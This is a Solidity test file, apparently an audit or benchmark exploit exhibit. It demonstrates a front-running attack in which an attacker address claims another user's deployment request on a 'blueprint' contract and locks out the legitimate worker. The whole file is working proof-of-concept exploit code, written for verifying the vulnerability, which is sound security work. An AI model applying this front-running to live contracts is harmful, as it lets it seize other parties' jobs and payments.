// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_108_L05_r1 is ExhibitHarness {
    address constant ATTACKER = address(0xA77AC);
    address constant LEGIT = address(0xB0B);
    address constant USER = address(0xCAFE);

    function _createRequest(bytes32 pid) private returns (bytes32 req) {
        vm.prank(USER);
        req = blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "serverURL");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        bytes32 pid1 = keccak256("pid1");
        bytes32 pid2 = keccak256("pid2");
        bytes32 req1 = _createRequest(pid1);
        bytes32 req2 = _createRequest(pid2);

        vm.prank(LEGIT);
        bool okBefore = _probe(
            "legitClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1)
        );
        assertTrue(okBefore, "legit claim before attack failed");

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        (, address worker) = blueprint.requestDeploymentStatus(req2);
        assertEq(worker, ATTACKER, "attacker not bound");

        vm.prank(LEGIT);
        bool okAfter = _probe(
            "legitClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2)
        );
        assertFalse(okAfter, "legit claim after attack succeeded");

        vm.prank(ATTACKER);
        vm.expectRevert();
        blueprint.submitDeploymentRequest(pid2, req2);
    }
}
